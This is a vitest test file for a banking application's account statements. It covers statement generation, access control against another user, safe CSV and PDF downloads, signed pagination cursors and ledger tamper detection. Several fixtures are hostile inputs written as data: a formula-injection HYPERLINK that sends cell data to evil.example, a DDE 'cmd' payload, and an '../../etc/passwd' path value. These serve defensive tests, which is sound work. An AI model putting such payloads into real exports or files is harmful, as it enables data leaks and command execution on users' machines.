import { beforeAll, describe, expect, it } from 'vitest';
import { query, queryOne, withTransaction } from '../../src/core/db.js';
import { generateDueStatements } from '../../src/modules/accounts/statements.js';
import { module as accountsModule } from '../../src/modules/accounts/index.js';
import { anon } from '../helpers.js';
import {
  as,
  auditCount,
  createUser,
  nextMonthPlus,
  openViaApi,
  postToAccount,
  type TestUser,
} from './fixtures.js';

const MISSING = '00000000-0000-4000-8000-000000000000';
const thisMonth = new Date().toISOString().slice(0, 7);

async function statementsOf(accountId: string) {
  return query<{ id: string; period_start: string; entry_count: number }>(
    'SELECT id, period_start::text, entry_count FROM account_statements WHERE account_id = $1 ORDER BY period_start',
    [accountId],
  );
}

/** Supertest binary parser so PDFs and CSVs arrive as Buffers. */
function binary(res: NodeJS.ReadableStream & { setEncoding: (e: string) => void }, cb: (e: Error | null, b: Buffer) => void) {
  const chunks: Buffer[] = [];
  res.on('data', (c: Buffer) => chunks.push(Buffer.from(c)));
  res.on('end', () => cb(null, Buffer.concat(chunks)));
}

describe('statements', () => {
  let owner: TestUser;
  let attacker: TestUser;
  let acct: string;
  let statementId: string;

  beforeAll(async () => {
    owner = await createUser();
    attacker = await createUser();
    acct = await openViaApi(owner, { type: 'checking', currency: 'USD', nickname: 'Main' });
    await postToAccount(acct, 10_000n, 'Salary ACME');
    await postToAccount(acct, -2_500n, '=HYPERLINK("http://evil.example/?leak="&A1,"Refund")', 'card_auth');
    await postToAccount(acct, -100n, '+cmd|\' /C calc\'!A0', 'card_auth');
    await postToAccount(acct, 50n, 'Caf\u00e9 (refund) \\ "quoted"', 'adjustment');
    const res = await generateDueStatements({ asOf: nextMonthPlus(new Date()) });
    expect(res.failures).toBe(0);
    const rows = await statementsOf(acct);
    expect(rows).toHaveLength(1);
    statementId = rows[0]!.id;
  });

  it('exposes the jobs through ModuleDef', () => {
    expect(accountsModule.jobs?.map((j) => j.name).sort()).toEqual(
      ['accounts.expire-holds', 'accounts.interest', 'accounts.statements'],
    );
    expect(accountsModule.mounts.map((m) => m.basePath)).toEqual(['/api/accounts', '/api/statements']);
  });

  it('does not generate statements for the month in progress', async () => {
    const u = await createUser();
    const a = await openViaApi(u);
    await generateDueStatements({ asOf: new Date() });
    expect(await statementsOf(a)).toHaveLength(0);
  });

  it('respects the settlement grace period after month end', async () => {
    const u = await createUser();
    const a = await openViaApi(u);
    const now = new Date();
    const justAfterMonthEnd = new Date(Date.UTC(now.getUTCFullYear(), now.getUTCMonth() + 1, 1, 1));
    await generateDueStatements({ asOf: justAfterMonthEnd });
    expect(await statementsOf(a)).toHaveLength(0);
  });

  it('computes figures correctly and is idempotent', async () => {
    const s = await queryOne<Record<string, string>>(
      'SELECT opening_balance_minor, closing_balance_minor, total_credits_minor, total_debits_minor, entry_count FROM account_statements WHERE id = $1',
      [statementId],
    );
    expect(s).toMatchObject({
      opening_balance_minor: '0',
      closing_balance_minor: '7450',
      total_credits_minor: '10050',
      total_debits_minor: '2600',
      entry_count: 4,
    });
    const again = await generateDueStatements({ asOf: nextMonthPlus(new Date()) });
    expect(again.failures).toBe(0);
    expect(await statementsOf(acct)).toHaveLength(1);
  });

  it('statements are immutable at the database level', async () => {
    await expect(query('UPDATE account_statements SET closing_balance_minor = 0 WHERE id = $1', [statementId])).rejects.toThrow(
      /immutable/,
    );
    await expect(query('DELETE FROM account_statements WHERE id = $1', [statementId])).rejects.toThrow(/immutable/);
  });

  it('lists statements for the owner', async () => {
    const r = await as(owner).get(`/api/accounts/${acct}/statements`);
    expect(r.status).toBe(200);
    expect(r.body.nextCursor).toBeNull();
    expect(r.body.items).toHaveLength(1);
    expect(r.body.items[0]).toMatchObject({
      id: statementId,
      accountId: acct,
      period: thisMonth,
      openingBalance: '0.00',
      closingBalance: '74.50',
      totalCredits: '100.50',
      totalDebits: '26.00',
      entryCount: 4,
      currency: 'USD',
      formats: ['csv', 'pdf'],
    });
  });

  it('gets statement metadata for the owner only', async () => {
    expect((await as(owner).get(`/api/statements/${statementId}`)).body.id).toBe(statementId);
    expect((await as(attacker).get(`/api/statements/${statementId}`)).status).toBe(404);
    expect((await as(attacker).get(`/api/statements/${MISSING}`)).status).toBe(404);
    expect((await as(attacker).get('/api/statements/../accounts')).status).not.toBe(200);
    expect((await anon().get(`/api/statements/${statementId}`)).status).toBe(401);
  });

  it('IDOR: cannot list another user\'s statements', async () => {
    const r = await as(attacker).get(`/api/accounts/${acct}/statements`);
    expect(r.status).toBe(404);
  });

  it('IDOR: cannot download another user\'s statement in any format', async () => {
    for (const format of ['csv', 'pdf']) {
      const r = await as(attacker).get(`/api/statements/${statementId}/download?format=${format}`);
      expect(r.status).toBe(404);
      expect(r.headers['content-disposition']).toBeUndefined();
    }
    expect(await auditCount('statement.downloaded', statementId)).toBe(0);
    expect((await anon().get(`/api/statements/${statementId}/download`)).status).toBe(401);
  });

  it('downloads a formula-injection-safe CSV as an attachment', async () => {
    const r = await as(owner).get(`/api/statements/${statementId}/download?format=csv`).buffer(true).parse(binary);
    expect(r.status).toBe(200);
    expect(r.headers['content-type']).toBe('text/csv; charset=utf-8');
    expect(r.headers['content-disposition']).toMatch(/^attachment; filename="securebank-statement-\d{4}-\d{4}-\d{2}\.csv"$/);
    expect(r.headers['x-content-type-options']).toBe('nosniff');
    expect(r.headers['cache-control']).toBe('no-store');
    const csv = (r.body as Buffer).toString('utf8');
    const rows = csv.trimEnd().split('\r\n');
    expect(rows).toHaveLength(7);
    expect(csv).toContain(`"'=HYPERLINK(""http://evil.example/?leak=""&A1,""Refund"")"`);
    expect(csv).toContain(`"'+cmd|' /C calc'!A0"`);
    expect(csv).toContain('"-25.00"');
    expect(csv).toContain('"Caf\u00e9 (refund) \\ ""quoted"""');
    // No cell may begin with a raw formula trigger.
    for (const row of rows) {
      for (const cell of row.match(/"(?:[^"]|"")*"/g) ?? []) {
        const inner = cell.slice(1, -1);
        if (/^-?\d+\.\d{2}$/.test(inner)) continue;
        expect(inner, cell).not.toMatch(/^[=+\-@\t\r]/);
      }
    }
    expect(await auditCount('statement.downloaded', statementId)).toBeGreaterThanOrEqual(1);
  });

  it('downloads a valid PDF that safely contains hostile text', async () => {
    const r = await as(owner).get(`/api/statements/${statementId}/download?format=pdf`).buffer(true).parse(binary);
    expect(r.status).toBe(200);
    expect(r.headers['content-type']).toBe('application/pdf');
    expect(r.headers['content-disposition']).toMatch(/^attachment; filename="securebank-statement-\d{4}-\d{4}-\d{2}\.pdf"$/);
    const pdf = (r.body as Buffer).toString('latin1');
    expect(pdf.startsWith('%PDF-1.4')).toBe(true);
    expect(pdf.trimEnd().endsWith('%%EOF')).toBe(true);
    expect(Number(r.headers['content-length'])).toBe((r.body as Buffer).length);
    expect(pdf).toContain('Cafe \\(refund\\) \\\\ "quoted"');
    expect(pdf).toContain('Salary ACME');
    expect(pdf).not.toMatch(/\/JavaScript|\/OpenAction|\/AA |\/Launch/);
    // Full account number never appears, only the masked form.
    const n = await queryOne<{ account_number: string }>('SELECT account_number FROM accounts WHERE id = $1', [acct]);
    expect(pdf).not.toContain(n!.account_number);
    expect(pdf).toContain(`****${n!.account_number.slice(-4)}`);
  });

  it('defaults to PDF and validates the format', async () => {
    const r = await as(owner).get(`/api/statements/${statementId}/download`);
    expect(r.headers['content-type']).toBe('application/pdf');
    for (const qs of ['format=html', 'format=../../etc/passwd', 'format=csv&format=pdf', 'format=csv&filename=x.html']) {
      expect((await as(owner).get(`/api/statements/${statementId}/download?${qs}`)).status).toBe(400);
    }
    expect((await as(owner).get('/api/statements/not-a-uuid/download')).status).toBe(400);
  });

  it('statement content stays stable after later activity', async () => {
    await postToAccount(acct, 999n, 'Later deposit');
    const r = await as(owner).get(`/api/statements/${statementId}/download?format=csv`).buffer(true).parse(binary);
    expect(r.status).toBe(200);
    expect((r.body as Buffer).toString('utf8')).not.toContain('Later deposit');
  });

  it('refuses to serve a statement whose ledger was tampered with', async () => {
    const u = await createUser();
    const a = await openViaApi(u);
    const tx = await postToAccount(a, 5_000n, 'Original description');
    await generateDueStatements({ asOf: nextMonthPlus(new Date()) });
    const [s] = await statementsOf(a);
    await withTransaction(async (c) => {
      await c.query('ALTER TABLE ledger_transactions DISABLE TRIGGER ledger_tx_immutable');
      await c.query(`UPDATE ledger_transactions SET description = 'Tampered' WHERE id = $1`, [tx]);
      await c.query('ALTER TABLE ledger_transactions ENABLE TRIGGER ledger_tx_immutable');
    });
    const r = await as(u).get(`/api/statements/${s!.id}/download?format=csv`);
    expect(r.status).toBe(409);
    expect(r.body.error.code).toBe('STATEMENT_UNAVAILABLE');
    expect(await auditCount('statement.integrity_failure', s!.id)).toBe(1);
    expect(await auditCount('statement.downloaded', s!.id)).toBe(0);
  });

  describe('multi-month accounts', () => {
    let u: TestUser;
    let a: string;

    beforeAll(async () => {
      u = await createUser();
      a = await openViaApi(u, { type: 'savings', currency: 'GBP' });
      await query(`UPDATE accounts SET created_at = now() - interval '4 months' WHERE id = $1`, [a]);
      await postToAccount(a, 1_000n, 'Recent deposit');
      await generateDueStatements({ asOf: nextMonthPlus(new Date()) });
    });

    it('backfills one statement per month since opening', async () => {
      const rows = await statementsOf(a);
      expect(rows.length).toBeGreaterThanOrEqual(5);
      expect(rows[rows.length - 1]!.period_start.slice(0, 7)).toBe(thisMonth);
      expect(rows.slice(0, -1).every((r) => r.entry_count === 0)).toBe(true);
    });

    it('paginates newest first with a tamper-proof cursor', async () => {
      const p1 = await as(u).get(`/api/accounts/${a}/statements?limit=2`);
      expect(p1.body.items).toHaveLength(2);
      expect(p1.body.items[0].period).toBe(thisMonth);
      const p2 = await as(u).get(`/api/accounts/${a}/statements?limit=2&cursor=${encodeURIComponent(p1.body.nextCursor)}`);
      expect(p2.status).toBe(200);
      expect(p2.body.items[0].period < p1.body.items[1].period).toBe(true);

      const [body, sig] = (p1.body.nextCursor as string).split('.') as [string, string];
      const payload = JSON.parse(Buffer.from(body, 'base64url').toString('utf8'));
      payload.k = ['2999-01-01'];
      const forged = `${Buffer.from(JSON.stringify(payload)).toString('base64url')}.${sig}`;
      expect((await as(u).get(`/api/accounts/${a}/statements?cursor=${encodeURIComponent(forged)}`)).status).toBe(400);
      // Transaction-history cursors are not accepted here and vice versa.
      expect((await as(u).get(`/api/accounts/${a}/transactions?cursor=${encodeURIComponent(p1.body.nextCursor)}`)).status).toBe(400);
      // Another user's cursor against their own account is rejected.
      const v = await createUser();
      const va = await openViaApi(v);
      expect((await as(v).get(`/api/accounts/${va}/statements?cursor=${encodeURIComponent(p1.body.nextCursor)}`)).status).toBe(400);
    });

    it('filters by year and validates the query', async () => {
      const year = new Date().getUTCFullYear();
      const r = await as(u).get(`/api/accounts/${a}/statements?year=${year}&limit=60`);
      expect(r.body.items.every((i: { period: string }) => i.period.startsWith(String(year)))).toBe(true);
      for (const qs of ['year=1999', 'year=abc', 'limit=0', 'limit=61', 'sort=asc']) {
        expect((await as(u).get(`/api/accounts/${a}/statements?${qs}`)).status).toBe(400);
      }
    });
  });

  it('closed accounts stop receiving statements after the month of closure', async () => {
    const u = await createUser({ stepUp: true });
    const closed = await openViaApi(u);
    const open = await openViaApi(u, { type: 'savings', currency: 'USD' });
    expect((await as(u).post(`/api/accounts/${closed}/close`).send({ confirm: true })).status).toBe(200);
    await generateDueStatements({ asOf: nextMonthPlus(nextMonthPlus(new Date(), 0)) });
    expect(await statementsOf(closed)).toHaveLength(1);
    expect(await statementsOf(open)).toHaveLength(2);
    // closed accounts' statements remain downloadable by the owner
    const [s] = await statementsOf(closed);
    expect((await as(u).get(`/api/statements/${s!.id}/download?format=csv`)).status).toBe(200);
  });

  it('notifies owners when statements are ready', async () => {
    const n = await queryOne('SELECT 1 FROM notification_outbox WHERE user_id = $1 AND template = $2', [owner.id, 'statement_ready']);
    expect(n).toBeDefined();
  });
});
